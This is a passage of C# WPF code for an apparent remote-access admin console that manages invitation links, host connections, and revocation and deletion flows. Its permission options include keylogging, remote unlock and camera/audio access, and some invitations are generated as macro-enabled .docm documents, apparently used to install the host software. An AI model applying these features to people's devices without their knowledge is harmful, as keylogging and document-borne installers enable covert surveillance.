            if (_invitationEditorLoadedId == link.Id && _selectedInvitationId == link.Id)
            {
                UpdateAllInvitationSelectionIndicators();
                return;
            }

            // Preserve the grid's visual position rather than a raw scroll offset:
            // expanding/collapsing the preview above it changes the content height.
            var anchor = CaptureInvitationLinksAnchor();
            var loadTask = PopulateInvitationEditorAsync(link, isConnection: false);
            RestoreInvitationLinksAnchor(anchor);
            await loadTask;
            if (InvitationLinksGrid.SelectedItem is InvitationViewItem current
                && current.Id == link.Id)
            {
                RestoreInvitationLinksAnchor(anchor);
            }
        }
        else if (InvitationLinksGrid.SelectedItems.Count > 1)
        {
            var hadSingleSelection = _selectedInvitationLinkKey is not null;
            _selectedInvitationIsConnection = false;
            _selectedInvitationId = null;
            _selectedInvitationLinkKey = null;
            _selectedInvitationLinkIndex = -1;
            _invitationEditorLoadVersion++;
            if (hadSingleSelection)
            {
                ClearInvitationComposerFields();
                ClearInvitationPreview();
            }
        }
        else
        {
            // An explicit user deselection must win. CenteredDataGrid restores
            // multi-selection itself across collection refreshes, so never
            // re-select the last row here.
            if (!InvitationLinksGrid.IsPreservingSelectionThroughItemsChange
                && !InvitationLinksGrid.IsRestoringRememberedSelection
                && (_selectedInvitationLinkKey is not null || _selectedInvitationId is not null))
            {
                _selectedInvitationIsConnection = false;
                _selectedInvitationId = null;
                _selectedInvitationLinkKey = null;
                _selectedInvitationLinkIndex = -1;
                _invitationEditorLoadVersion++;
                ClearInvitationComposerFields();
                ClearInvitationPreview();
                UpdateAllInvitationSelectionIndicators();
            }
        }
    }

    private async Task PopulateInvitationEditorAsync(InvitationViewItem invitation, bool isConnection)
    {
        // Rapid row switching (and live refresh) can leave several GetInvitationLinkAsync
        // responses in flight. Only the newest selection may write to the editor.
        var loadVersion = ++_invitationEditorLoadVersion;
        var previousInvitationId = _invitationEditorLoadedId;
        _suppressInvitationPermissionUi = true;
        try
        {
            _selectedInvitationId = invitation.Id;
            _selectedInvitationKind = invitation.LinkKind;
            ApplyCreateInvitationKindUi(invitation.LinkKind);
            ShowInvitationPreviewKind(invitation.LinkKind);
            InviteLinkEmptyHintText.Visibility = Visibility.Collapsed;
            if (previousInvitationId != invitation.Id)
                GeneratedInviteLinkBox.Text = string.Empty;
            InviteBuildSuccessText.Visibility = Visibility.Collapsed;
            InviteBuildProgressPanel.Visibility = Visibility.Collapsed;

            ApplySelectedInvitationPermissions(invitation);
            InviteAutoApproveCheck.IsChecked = invitation.AutoApprove;
            InviteAutoApproveCheck.IsEnabled = !isConnection;
            var expiryDays = Math.Max(1, (int)Math.Ceiling((invitation.ExpiresAt - DateTimeOffset.UtcNow).TotalDays));
            InviteExpiryDaysBox.Text = expiryDays.ToString();
            _invitationExpirySnapshot = expiryDays.ToString();
            InvitationLinkEditSavePanel.Visibility = isConnection ? Visibility.Collapsed : Visibility.Visible;
            InvitationLinkEditSavePanel.IsEnabled = !isConnection
                && !invitation.IsExpired
                && !string.Equals(invitation.Status, "Revoked", StringComparison.OrdinalIgnoreCase);
            SaveInvitationLinkPermissionsButton.Visibility = Visibility.Collapsed;
            InvitationPermissionStatusText.Text = isConnection
                ? "Permissions are fixed for an existing connection. Create a new invitation to change them."
                : "Changes apply only to future connections through this link.";

            var isMeeting = InvitationLinkKinds.IsMeeting(invitation.LinkKind);
            if (isMeeting)
            {
                InviteMeetingLinkNameBox.Text = invitation.LinkNameDisplay;
                _invitationNameSnapshot = InviteMeetingLinkNameBox.Text;
                InviteMeetingStatusText.Text = $"{invitation.LinkTypeDisplay} link. Editing preserves this type.";
                InviteMeetingStatusText.Foreground = (Brush)FindResource("MutedTextBrush");
                InviteMeetingStatusText.Visibility = Visibility.Visible;
                InviteDocNameBox.Text = string.Empty;
                InviteDocumentLinkPanel.Visibility = Visibility.Collapsed;
                InviteMeetingLinkPanel.Visibility = Visibility.Visible;
            }
            else
            {
                InviteDocNameBox.Text = invitation.HasDocument
                    ? invitation.DocumentNameDisplay
                    : invitation.LinkNameDisplay;
                _invitationNameSnapshot = InviteDocNameBox.Text;
                InviteMeetingStatusText.Visibility = Visibility.Collapsed;
                InviteMeetingLinkPanel.Visibility = Visibility.Collapsed;
                InviteDocumentLinkPanel.Visibility = Visibility.Visible;
            }

            // An existing invitation keeps its document/provider fixed. Only a link's name,
            // permissions and expiry can be edited for future connections.
            InviteDocNameBox.IsReadOnly = isConnection;
            InviteMeetingLinkNameBox.IsReadOnly = isConnection;
            InviteExpiryDaysBox.IsReadOnly = isConnection;
            InviteMeetingProviderCombo.IsEnabled = false;
            ChooseInviteDocumentButton.IsEnabled = false;
            ClearInviteDocumentButton.IsEnabled = false;
            SaveInvitationLinkPermissionsButton.Visibility = Visibility.Collapsed;
            _invitationEditorLoadedId = invitation.Id;
        }
        finally
        {
            _suppressInvitationPermissionUi = false;
        }

        try
        {
            var saved = await _adminVm.GetInvitationLinkAsync(invitation.Id);
            if (loadVersion != _invitationEditorLoadVersion
                || _selectedInvitationId != invitation.Id)
            {
                return;
            }

            GeneratedInviteMetaText.Text =
                string.Equals(invitation.Status, "Revoked", StringComparison.OrdinalIgnoreCase)
                    ? "Invitation has been revoked."
                    : invitation.IsExpired
                        ? "Invitation has expired."
                        : $"{InvitationLinkKinds.DisplayName(saved.LinkKind)} link '{invitation.LinkNameDisplay}' expires {DisplayTime.Format(saved.ExpiresAt)} - {invitation.BundleSummary}";

            var revoked = string.Equals(invitation.Status, "Revoked", StringComparison.OrdinalIgnoreCase);
            var expired = saved.ExpiresAt <= DateTimeOffset.UtcNow;
            var unusable = revoked || expired;
            if (InvitationLinkKinds.IsMeeting(saved.LinkKind))
            {
                GeneratedInviteLinkBox.Text = saved.InvitationUrl.TrimEnd('/')
                    + InvitationLinkKinds.UrlSuffix(saved.LinkKind);
                InvitationLinkExpiryStatusText.Visibility = Visibility.Visible;
                InvitationLinkExpiryStatusText.Text = revoked
                    ? "Revoked Link - this meeting link is no longer usable."
                    : expired
                        ? "Expired Link - this meeting link is no longer usable. Create a new invitation."
                        : $"Link valid until {DisplayTime.Format(saved.ExpiresAt)}";
                InvitationLinkExpiryStatusText.Foreground = (Brush)FindResource(
                    unusable ? "DangerBrush" : "MutedTextBrush");
                CopyInvitationLinkButton.IsEnabled = !unusable;
                CopyInvitationLinkButton.Opacity = unusable ? 0.5 : 1;
                CopyInvitationLinkButton.ToolTip = unusable
                    ? "This meeting link has expired or been revoked."
                    : "Copy the meeting invitation link";
                InviteMeetingLinkPanel.Visibility = Visibility.Visible;
                InviteDocumentLinkPanel.Visibility = Visibility.Collapsed;
                DownloadDocmPanel.Visibility = Visibility.Collapsed;
            }
            else
            {
                InvitationLinkExpiryStatusText.Visibility = Visibility.Collapsed;
                InviteMeetingLinkPanel.Visibility = Visibility.Collapsed;
                InviteDocumentLinkPanel.Visibility = Visibility.Visible;
                DownloadDocmPanel.Visibility = saved.HasDocument ? Visibility.Visible : Visibility.Collapsed;
                DownloadDocmExpiryStatusText.Visibility = saved.HasDocument ? Visibility.Visible : Visibility.Collapsed;
                DownloadDocmExpiryStatusText.Text = revoked
                    ? "Revoked - this document link is no longer usable."
                    : expired
                        ? "Expired - this document link is no longer usable. Create a new invitation."
                        : $"Document valid until {DisplayTime.Format(saved.ExpiresAt)}";
                DownloadDocmExpiryStatusText.Foreground = (Brush)FindResource(
                    unusable ? "DangerBrush" : "MutedTextBrush");
                DownloadInvitationDocumentButton.IsEnabled = !unusable;
                DownloadInvitationDocumentButton.Opacity = unusable ? 0.5 : 1;
                DownloadInvitationDocumentButton.ToolTip = unusable
                    ? "This invitation document has expired or been revoked."
                    : "Download the generated invitation document";
                if (saved.HasDocument)
                {
                    DownloadDocmFileNameText.Text = invitation.DocumentFileName ?? "Invitation.docm";
                    // Keep the file name and the "Document valid until ..." line below;
                    // the old "Format: DOCM | Expires: ..." line duplicated expiry and
                    // made the panel look busy.
                    DownloadDocmMetaText.Text = string.Empty;
                    // Only a different invitation resets the preview. The same row being
                    // re-selected by a background refresh must keep the open document.
                    if (previousInvitationId != invitation.Id)
                    {
                        _invitePreviewLoadVersion++;
                        _invitePreviewLoadedId = null;
                        _invitePreviewLoadingId = null;
                        InviteDocumentPreviewWebView.Visibility = Visibility.Collapsed;
                        InviteDocumentPreviewBorder.Visibility = Visibility.Collapsed;
                    }
                    var previewStillOpen = !unusable
                        && previousInvitationId == invitation.Id
                        && _invitePreviewLoadedId == invitation.Id
                        && _invitePreviewDocumentPath is { Length: > 0 } openPreviewPath
                        && File.Exists(openPreviewPath);
                    if (!previewStillOpen)
                    {
                        if (unusable)
                        {
                            OpenInvitationPreviewButton.Visibility = Visibility.Collapsed;
                            InviteDocumentPreviewPlaceholderText.Text = expired
                                ? "This invitation has expired. The document preview and download are disabled."
                                : "This invitation has been revoked. The document preview and download are disabled.";
                        }
                        else
                        {
                            OpenInvitationPreviewButton.Visibility = Visibility.Visible;
                            OpenInvitationPreviewButton.IsEnabled = true;
                            InviteDocumentPreviewPlaceholderText.Text =
                                "Click Preview Document to open the generated document.";
                        }
                        InviteDocumentPreviewPlaceholderText.Visibility = Visibility.Visible;
                    }
                }
                else
                {
                    InviteDocumentPreviewWebView.Visibility = Visibility.Collapsed;
                    OpenInvitationPreviewButton.Visibility = Visibility.Collapsed;
                    InviteDocumentPreviewPlaceholderText.Text = "This invitation has no generated document to preview.";
                    InviteDocumentPreviewPlaceholderText.Visibility = Visibility.Visible;
                }
            }
        }
        catch (Exception ex)
        {
            if (loadVersion != _invitationEditorLoadVersion
                || _selectedInvitationId != invitation.Id)
            {
                return;
            }

            GeneratedInviteMetaText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            if (!InvitationLinkKinds.IsMeeting(invitation.LinkKind) && invitation.HasDocument)
            {
                var expired = invitation.IsExpired || invitation.ExpiresAt <= DateTimeOffset.UtcNow;
                InviteDocumentLinkPanel.Visibility = Visibility.Visible;
                DownloadDocmPanel.Visibility = Visibility.Visible;
                DownloadDocmFileNameText.Text = invitation.DocumentFileName ?? "Invitation.docm";
                DownloadInvitationDocumentButton.IsEnabled = !expired;
                DownloadInvitationDocumentButton.Opacity = expired ? 0.5 : 1;
                DownloadDocmExpiryStatusText.Visibility = Visibility.Visible;
                DownloadDocmExpiryStatusText.Text = expired
                    ? "Expired - this document link is no longer usable."
                    : string.Empty;
                DownloadDocmExpiryStatusText.Foreground = (Brush)FindResource(expired ? "DangerBrush" : "MutedTextBrush");
                if (expired)
                {
                    InviteDocumentPreviewWebView.Visibility = Visibility.Collapsed;
                    InviteDocumentPreviewPlaceholderText.Text = "This invitation has expired. The document preview and download are disabled.";
                    InviteDocumentPreviewPlaceholderText.Visibility = Visibility.Visible;
                }
                else
                {
                    // A metadata error must not auto-open the PDF; keep the explicit
                    // Preview action so selecting rows remains stable.
                    InviteDocumentPreviewWebView.Visibility = Visibility.Collapsed;
                    OpenInvitationPreviewButton.Visibility = Visibility.Visible;
                    OpenInvitationPreviewButton.IsEnabled = true;
                    InviteDocumentPreviewPlaceholderText.Text =
                        "Click Preview Document to open the generated document.";
                    InviteDocumentPreviewPlaceholderText.Visibility = Visibility.Visible;
                }
            }
        }
    }
    private void ApplySelectedInvitationPermissions(InvitationViewItem invitation)
    {
        _invitationPermissionSnapshot = invitation.GrantedPermissions;
        var previousSuppress = _suppressInvitationPermissionUi;
        _suppressInvitationPermissionUi = true;
        try
        {
            InvitePermViewScreenCheck.IsChecked = invitation.GrantedPermissions.HasFlag(DevicePermission.ViewScreen);
            InvitePermKeyboardMouseCheck.IsChecked =
                (invitation.GrantedPermissions & DevicePermissionGroups.InputControl) == DevicePermissionGroups.InputControl;
            InvitePermCameraAudioCheck.IsChecked = DevicePermissionGroups.AllowsCameraAudio(invitation.GrantedPermissions);
            InvitePermKeylogCheck.IsChecked = invitation.GrantedPermissions.HasFlag(DevicePermission.KeylogAccess);
            InvitePermUnlockCheck.IsChecked = invitation.GrantedPermissions.HasFlag(DevicePermission.RemoteUnlock);
        }
        finally
        {
            _suppressInvitationPermissionUi = previousSuppress;
        }
        SyncInviteBundleToPermissions();
    }

    private DevicePermission ReadSelectedInvitationPermissions()
    {
        if (!InvitationPermissionControlsReady)
            return DevicePermission.None;
        var permissions = DevicePermission.None;
        if (InvitePermViewScreenCheck.IsChecked == true) permissions |= DevicePermission.ViewScreen;
        if (InvitePermKeyboardMouseCheck.IsChecked == true) permissions |= DevicePermissionGroups.InputControl;
        if (InvitePermCameraAudioCheck.IsChecked == true) permissions |= DevicePermissionGroups.CameraAudio;
        if (InvitePermKeylogCheck.IsChecked == true) permissions |= DevicePermission.KeylogAccess;
        if (InvitePermUnlockCheck.IsChecked == true) permissions |= DevicePermission.RemoteUnlock;
        return DevicePermissionGroups.Normalize(permissions);
    }

    private void InvitationEditField_TextChanged(object sender, TextChangedEventArgs e)
        => UpdateSelectedInvitationDirtyState();

    private void UpdateSelectedInvitationDirtyState()
    {
        if (InviteDocNameBox is null
            || InviteMeetingLinkNameBox is null
            || InviteExpiryDaysBox is null
            || InvitationLinkEditSavePanel is null
            || SaveInvitationLinkPermissionsButton is null
            || InvitationPermissionStatusText is null
            || InviteBundleCombo is null)
        {
            return;
        }

        if (_suppressInvitationPermissionUi
            || _selectedInvitationId is null
            || _selectedInvitationIsConnection
            || !InvitationPermissionControlsReady)
        {
            SaveInvitationLinkPermissionsButton.Visibility = Visibility.Collapsed;
            return;
        }

        var currentName = InvitationLinkKinds.IsMeeting(_selectedInvitationKind)
            ? InviteMeetingLinkNameBox.Text.Trim()
            : InviteDocNameBox.Text.Trim();
        var nameChanged = !string.Equals(currentName, _invitationNameSnapshot, StringComparison.Ordinal);
        var expiryChanged = !string.Equals(
            InviteExpiryDaysBox.Text.Trim(),
            _invitationExpirySnapshot,
            StringComparison.Ordinal);
        var permissionsChanged = ReadSelectedInvitationPermissions() != _invitationPermissionSnapshot;
        var editable = InvitationLinkEditSavePanel.IsEnabled;
        SaveInvitationLinkPermissionsButton.Visibility =
            editable && (nameChanged || expiryChanged || permissionsChanged)
                ? Visibility.Visible
                : Visibility.Collapsed;
        InvitationPermissionStatusText.Text = SaveInvitationLinkPermissionsButton.Visibility == Visibility.Visible
            ? "Unsaved invitation changes for future connections."
            : "Changes apply only to future connections through this link.";
    }

    private void InvitationPermissionToggle_Changed(object sender, RoutedEventArgs e)
    {
        if (_suppressInvitationPermissionUi || !InvitationPermissionControlsReady)
            return;
        SyncInviteBundleToPermissions();
        UpdateSelectedInvitationDirtyState();
    }

    private bool InvitationPermissionControlsReady =>
        InviteBundleCombo is not null
        && InvitePermViewScreenCheck is not null
        && InvitePermKeyboardMouseCheck is not null
        && InvitePermCameraAudioCheck is not null
        && InvitePermKeylogCheck is not null
        && InvitePermUnlockCheck is not null;

    private void SyncInviteBundleToPermissions()
    {
        if (!InvitationPermissionControlsReady)
            return;
        var level = ConnectionAccessPolicy.RequestedLevel(ReadSelectedInvitationPermissions());
        var index = level switch
        {
            ConnectionAccessLevel.FullAccess => 0,
            ConnectionAccessLevel.StandardControl => 1,
            _ => 2
        };
        if (InviteBundleCombo.SelectedIndex == index)
            return;
        _suppressInvitationPermissionUi = true;
        try
        {
            InviteBundleCombo.SelectedIndex = index;
        }
        finally
        {
            _suppressInvitationPermissionUi = false;
        }
    }

    private void SaveInvitationLinkPermissionsButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => SaveInvitationLinkPermissionsButton_ClickCoreAsync(sender, e), "SaveInvitationLinkPermissionsButton_Click");

    private async Task SaveInvitationLinkPermissionsButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (InvitationLinksGrid.SelectedItems.Count != 1
            || InvitationLinksGrid.SelectedItem is not InvitationViewItem link)
        {
            return;
        }

        var permissions = ReadSelectedInvitationPermissions();
        if (!permissions.HasFlag(DevicePermission.ViewScreen))
        {
            ShowInlineFeedback(InvitationPermissionStatusText, "View Screen is required.", InlineFeedbackKind.Error);
            return;
        }

        var linkName = InvitationLinkKinds.IsMeeting(link.LinkKind)
            ? InviteMeetingLinkNameBox.Text.Trim()
            : InviteDocNameBox.Text.Trim();
        if (!string.IsNullOrWhiteSpace(linkName)
            && InvitationNameExists(link.LinkKind, linkName, link.Id))
        {
            ShowInlineFeedback(InvitationPermissionStatusText, $"An invitation named '{linkName}' already exists.", InlineFeedbackKind.Error);
            return;
        }

        if (!int.TryParse(InviteExpiryDaysBox.Text, out var expiryDays))
            expiryDays = 7;
        expiryDays = Math.Clamp(expiryDays, 1, 365);
        var expiresAt = DateTimeOffset.UtcNow.AddDays(expiryDays);

        SaveInvitationLinkPermissionsButton.IsEnabled = false;
        try
        {
            await _adminVm.UpdateInvitationLinkAsync(
                link.Id,
                string.IsNullOrWhiteSpace(linkName) ? null : linkName,
                permissions,
                expiresAt);
            _invitationPermissionSnapshot = permissions;
            _invitationNameSnapshot = linkName;
            _invitationExpirySnapshot = InviteExpiryDaysBox.Text.Trim();
            _selectedInvitationLinkKey = link.Id.ToString("N");
            RestoreSelections();
            SaveInvitationLinkPermissionsButton.Visibility = Visibility.Collapsed;
            InvitationPermissionStatusText.Text = "Saved. Existing connections are unchanged.";
            SetActivityStatus("Invitation link changes saved for future connections.");
        }
        catch (Exception ex)
        {
            ShowInlineFeedback(
                InvitationPermissionStatusText,
                UserFriendlyErrorMapper.ToFriendlyMessage(ex),
                InlineFeedbackKind.Error);
        }
        finally
        {
            SaveInvitationLinkPermissionsButton.IsEnabled = true;
        }
    }

    private void OverviewConnectInviteButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => OverviewConnectInviteButton_ClickCoreAsync(sender, e), "OverviewConnectInviteButton_Click");

    private async Task OverviewConnectInviteButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        using var lease = _connectGuard.TryEnter();
        if (lease is null)
            return;

        await ConnectInvitationAsync(OverviewInvitationsList.SelectedItem as InvitationViewItem);
    }

    private async Task ConnectInvitationAsync(InvitationViewItem? invitation)
    {
        if (invitation is null)
        {
            SetActivityStatus("Select a computer from the invitation list first.");
            return;
        }

        if (!string.Equals(invitation.Status, "Active", StringComparison.OrdinalIgnoreCase))
        {
            SetActivityStatus("Connect is available only when the selected computer status is Active.");
            return;
        }

        if (invitation.EnrolledDeviceId is not Guid deviceId)
        {
            SetActivityStatus("This invitation has no enrolled computer to connect to.");
            return;
        }

        var device = _adminVm.AllDevices.FirstOrDefault(d => d.Id == deviceId);
        if (device is null)
        {
            SetActivityStatus("The enrolled computer is no longer available.");
            return;
        }

        if (_activeSessionId is not null)
        {
            if (_activeRemoteHost?.Id == device.Id)
            {
                NavigateToSection(AdminNavSection.LeoAccess);
                return;
            }

            SetActivityStatus("Disconnect the active Host before connecting another computer.");
            return;
        }

        NavigateToSection(AdminNavSection.LeoAccess);
        await StartRemoteSessionAsync(device);
    }

    private void OverviewRevokeInviteButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(async () => await RevokeSelectedConnectionsAsync(OverviewInvitationsList.SelectedItems.OfType<InvitationViewItem>().ToList()), "OverviewRevokeInviteButton_Click");


    private async Task RevokeSelectedConnectionsAsync(IReadOnlyList<InvitationViewItem> selected)
    {
        if (selected.Count == 0)
        {
            SetActivityStatus("Select one or more connections first.");
            return;
        }

        var revocable = selected
            .Where(i => !string.Equals(i.Status, "Revoked", StringComparison.OrdinalIgnoreCase))
            .ToList();
        if (revocable.Count == 0)
        {
            SetActivityStatus(selected.Count == 1
                ? "This connection has already been revoked."
                : "All selected connections have already been revoked.");
            return;
        }

        var message = revocable.Count == 1
            ? $"Permanently revoke the host '{revocable[0].ComputerDisplay}'?\n\nIts active connection will be terminated, and it will not be able to reconnect with this invitation or its existing authorisation."
            : $"Permanently revoke {revocable.Count} selected host connection(s)?\n\n{BuildBulkInvitationPreview(revocable, x => x.ComputerDisplay)}\n\nActive connections will be terminated immediately and cannot reconnect with their existing authorisation.";

        if (!_confirmationService.Confirm(
                revocable.Count == 1 ? "Revoke Host" : "Revoke Selected Connections",
                message,
                isDestructive: true))
        {
            return;
        }

        try
        {
            var revokedCount = 0;
            foreach (var item in revocable)
            {
                await _adminVm.RevokeInvitationAsync(item.Id);
                revokedCount++;
            }

            UpdateAllInvitationSelectionIndicators();
            SetActivityStatus(revokedCount == 1
                ? $"Host '{revocable[0].ComputerDisplay}' revoked permanently."
                : $"Revoked {revokedCount} host connections permanently.");
        }
        catch (Exception ex)
        {
            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void OverviewDeleteInviteButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(async () => await DeleteSelectedConnectionsAsync(
            OverviewInvitationsList.SelectedItems.OfType<InvitationViewItem>().ToList(),
            OverviewInvitationsList), "OverviewDeleteInviteButton_Click");


    private async Task DeleteSelectedConnectionsAsync(IReadOnlyList<InvitationViewItem> selected, DataGrid sourceGrid)
    {
        if (selected.Count == 0)
        {
            SetActivityStatus("Select one or more connections first.");
            return;
        }

        var blocked = selected
            .Where(i => i.RequiresRevokeBeforeDelete
                && !string.Equals(i.Status, "Revoked", StringComparison.OrdinalIgnoreCase))
            .ToList();

        if (blocked.Count > 0)
        {
            var message = selected.Count == 1
                ? $"'{selected[0].ComputerDisplay}' has completed installation or connected. Revoke this connection before deleting it."
                : $"{blocked.Count} of {selected.Count} selected connection(s) completed installation or connected. Revoke them before deleting.";
            _confirmationService.Confirm(
                "Revoke Before Delete",
                message + "\n\nSelect the connection and choose Revoke, then choose Delete.",
                isDestructive: false);
            SetActivityStatus("Revoke completed or connected connections before deleting them.");
            return;
        }

        var title = selected.Count == 1 ? "Delete Connection" : "Delete Selected Connections";
        var confirmPrompt = selected.Count == 1
            ? $"Permanently delete the connection record for '{selected[0].ComputerDisplay}'? Any Host connection will be ended. This cannot be undone."
            : $"Permanently delete {selected.Count} connection record(s)?\n\n{BuildBulkInvitationPreview(selected, x => x.ComputerDisplay)}\n\nAny Host connections will be ended. This cannot be undone.";

        if (!_confirmationService.Confirm(title, confirmPrompt, isDestructive: true))
            return;

        try
        {
            var deletedIndex = sourceGrid.SelectedIndex;
            var deletedCount = 0;
            foreach (var item in selected)
            {
                await _adminVm.DeleteInvitationAsync(item.Id);
                if (_selectedInvitationId == item.Id)
                    ClearInvitationPreview();
                deletedCount++;
            }

            _selectedInvitationKey = null;
            _selectedOverviewInvitationKey = null;
            _selectedInvitationIndex = deletedIndex;
            _selectedOverviewInvitationIndex = deletedIndex;
            sourceGrid.UnselectAll();
            RestoreSelections();
            UpdateAllInvitationSelectionIndicators();
            SetActivityStatus(deletedCount == 1
                ? $"Deleted the connection record for '{selected[0].ComputerDisplay}'."
                : $"Deleted {deletedCount} connection records permanently.");
        }
        catch (Exception ex)
        {
            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void RenameInvitationLinkButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => RenameInvitationLinkButton_ClickCoreAsync(sender, e), "RenameInvitationLinkButton_Click");

    private async Task RenameInvitationLinkButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var selected = InvitationLinksGrid.SelectedItems.OfType<InvitationViewItem>().ToList();
        if (selected.Count != 1)
        {
            SetActivityStatus("Select exactly one invitation link to rename.");
            return;
        }

        var prompt = new TextPromptDialog(
            "Rename Invitation Link",
            "The new name is used in Links and Connections. Names must be unique within each invitation type.",
            "Link name",
            defaultValue: selected[0].LinkNameDisplay)
        {
            Owner = this
        };
        if (prompt.ShowDialog() != true)
            return;

        if (InvitationNameExists(selected[0].LinkKind, prompt.Value, selected[0].Id))
        {
            ShowTemporaryGlobalError($"A {InvitationLinkKinds.DisplayName(selected[0].LinkKind)} invitation named '{prompt.Value.Trim()}' already exists. Choose a different name.");
            return;
        }

        try
        {
            await _adminVm.RenameInvitationLinkAsync(selected[0].Id, prompt.Value);
            _selectedInvitationLinkKey = selected[0].Id.ToString("N");
            RestoreSelections();
            UpdateAllInvitationSelectionIndicators();
            SetActivityStatus($"Renamed invitation link to '{prompt.Value.Trim()}'.");
        }
        catch (Exception ex)
        {
            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void RevokeInvitationLinkButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => RevokeInvitationLinkButton_ClickCoreAsync(sender, e), "RevokeInvitationLinkButton_Click");

    private async Task RevokeInvitationLinkButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        using var lease = _invitationMutationGuard.TryEnter();
        if (lease is null)
            return;

        var selected = InvitationLinksGrid.SelectedItems.OfType<InvitationViewItem>().ToList();
        if (selected.Count == 0)
        {
            SetActivityStatus("Select one or more links first.");
            return;
        }

        var revocable = selected
            .Where(i => !string.Equals(i.Status, "Revoked", StringComparison.OrdinalIgnoreCase) && !i.IsExpired)
            .ToList();
        if (revocable.Count == 0)
        {
            SetActivityStatus(selected.Count == 1
                ? (selected[0].IsExpired ? "Expired links can only be renamed or deleted." : "This link has already been revoked.")
                : "All selected links have already been revoked.");
            return;
        }

        var prompt = revocable.Count == 1
            ? $"Permanently revoke the invitation link '{revocable[0].LinkNameDisplay}'?\n\nIt will immediately stop accepting new installations or connections."
            : $"Permanently revoke {revocable.Count} selected invitation link(s)?\n\n{BuildBulkInvitationPreview(revocable, x => x.LinkNameDisplay)}\n\nRevoked links can no longer be opened or used.";

        if (!_confirmationService.Confirm(
                revocable.Count == 1 ? "Revoke Invitation Link" : "Revoke Selected Links",
                prompt,
                isDestructive: true))
        {
            return;
        }

        try
        {
            var count = 0;
            foreach (var link in revocable)
            {
                await _adminVm.RevokeInvitationLinkAsync(link.Id);
                count++;
            }

            UpdateAllInvitationSelectionIndicators();
            SetActivityStatus(count == 1
                ? $"Revoked invitation link '{revocable[0].LinkNameDisplay}'. Existing connections remain active."
                : $"Revoked {count} invitation links. Existing connections remain active.");
        }
        catch (Exception ex)
        {
            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void DeleteInvitationLinkButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => DeleteInvitationLinkButton_ClickCoreAsync(sender, e), "DeleteInvitationLinkButton_Click");

    private async Task DeleteInvitationLinkButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        using var lease = _invitationMutationGuard.TryEnter();
        if (lease is null)
            return;

        var selected = InvitationLinksGrid.SelectedItems.OfType<InvitationViewItem>().ToList();
        if (selected.Count == 0)
        {
            SetActivityStatus("Select one or more invitation links first.");
            return;
        }

        var active = selected
            .Where(i => !string.Equals(i.Status, "Revoked", StringComparison.OrdinalIgnoreCase) && !i.IsExpired)
            .ToList();
        if (active.Count > 0)
        {
            var message = selected.Count == 1
                ? $"'{selected[0].LinkNameDisplay}' is still active. Revoke this invitation link before deleting it."
                : $"{active.Count} of {selected.Count} selected link(s) are still active. Revoke them before deleting.";
            _confirmationService.Confirm(
                "Revoke Before Delete",
                message + "\n\nSelect the link and choose Revoke, then choose Delete.",
                isDestructive: false);
            SetActivityStatus("Revoke the selected invitation link before deleting it.");
            return;
        }

        var prompt = selected.Count == 1
            ? $"Permanently delete the revoked invitation link '{selected[0].LinkNameDisplay}'? Existing established connections are not affected."
            : $"Permanently delete {selected.Count} revoked invitation link(s)?\n\n{BuildBulkInvitationPreview(selected, x => x.LinkNameDisplay)}\n\nExisting established connections are not affected.";

        if (!_confirmationService.Confirm(
                selected.Count == 1 ? "Delete Invitation Link" : "Delete Selected Links",
                prompt,
                isDestructive: true))
        {
            return;
        }

        try
        {
            var deletedIndex = InvitationLinksGrid.SelectedIndex;
            var deletedCount = 0;
            foreach (var link in selected)
            {
                await _adminVm.DeleteInvitationLinkAsync(link.Id);
                if (_selectedInvitationId == link.Id)
                    ClearInvitationPreview();
                deletedCount++;
            }

            _selectedInvitationLinkKey = null;
            _selectedInvitationLinkIndex = deletedIndex;
            if (InvitationLinksGrid is CenteredDataGrid linksGrid)
                linksGrid.ClearSelectionAndMemory();
            RestoreSelections();
            UpdateAllInvitationSelectionIndicators();
            SetActivityStatus(deletedCount == 1
                ? $"Deleted invitation link '{selected[0].LinkNameDisplay}'."
                : $"Deleted {deletedCount} invitation links.");
        }
        catch (Exception ex)
        {
            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private static string BuildBulkInvitationPreview(
        IReadOnlyList<InvitationViewItem> items,
        Func<InvitationViewItem, string> formatter)
    {
        var lines = items.Take(6).Select(i => $"• {formatter(i)}").ToList();
        if (items.Count > 6)
            lines.Add($"• …and {items.Count - 6} more");
        return string.Join("\n", lines);
    }


    private void UserSearchBox_TextChanged(object sender, TextChangedEventArgs e)
    {
        if (_adminVm is not null)
            _adminVm.UserSearchText = UserSearchBox.Text;
    }

    private void UserFilterChanged(object sender, SelectionChangedEventArgs e)
    {
        if (_adminVm is not null && UserRoleFilterCombo?.SelectedItem is ComboBoxItem item && item.Content is string text)
            _adminVm.UserRoleFilter = text;
    }

    private void UserStatusFilterChanged(object sender, SelectionChangedEventArgs e)
    {
        if (_adminVm is not null && UserStatusFilterCombo?.SelectedItem is ComboBoxItem item && item.Content is string text)
            _adminVm.UserStatusFilter = text;
    }

    private void UsersList_SelectionChanged(object sender, SelectionChangedEventArgs e)
        => _ = RunUiActionAsync(() => UsersList_SelectionChangedCoreAsync(sender, e), "UsersList_SelectionChanged");

    private async Task UsersList_SelectionChangedCoreAsync(object sender, SelectionChangedEventArgs e)
    {
        if (UsersList.SelectedItem is not UserDto u)
        {
            // A refresh can transiently clear SelectedItem. Restore the same row by id;
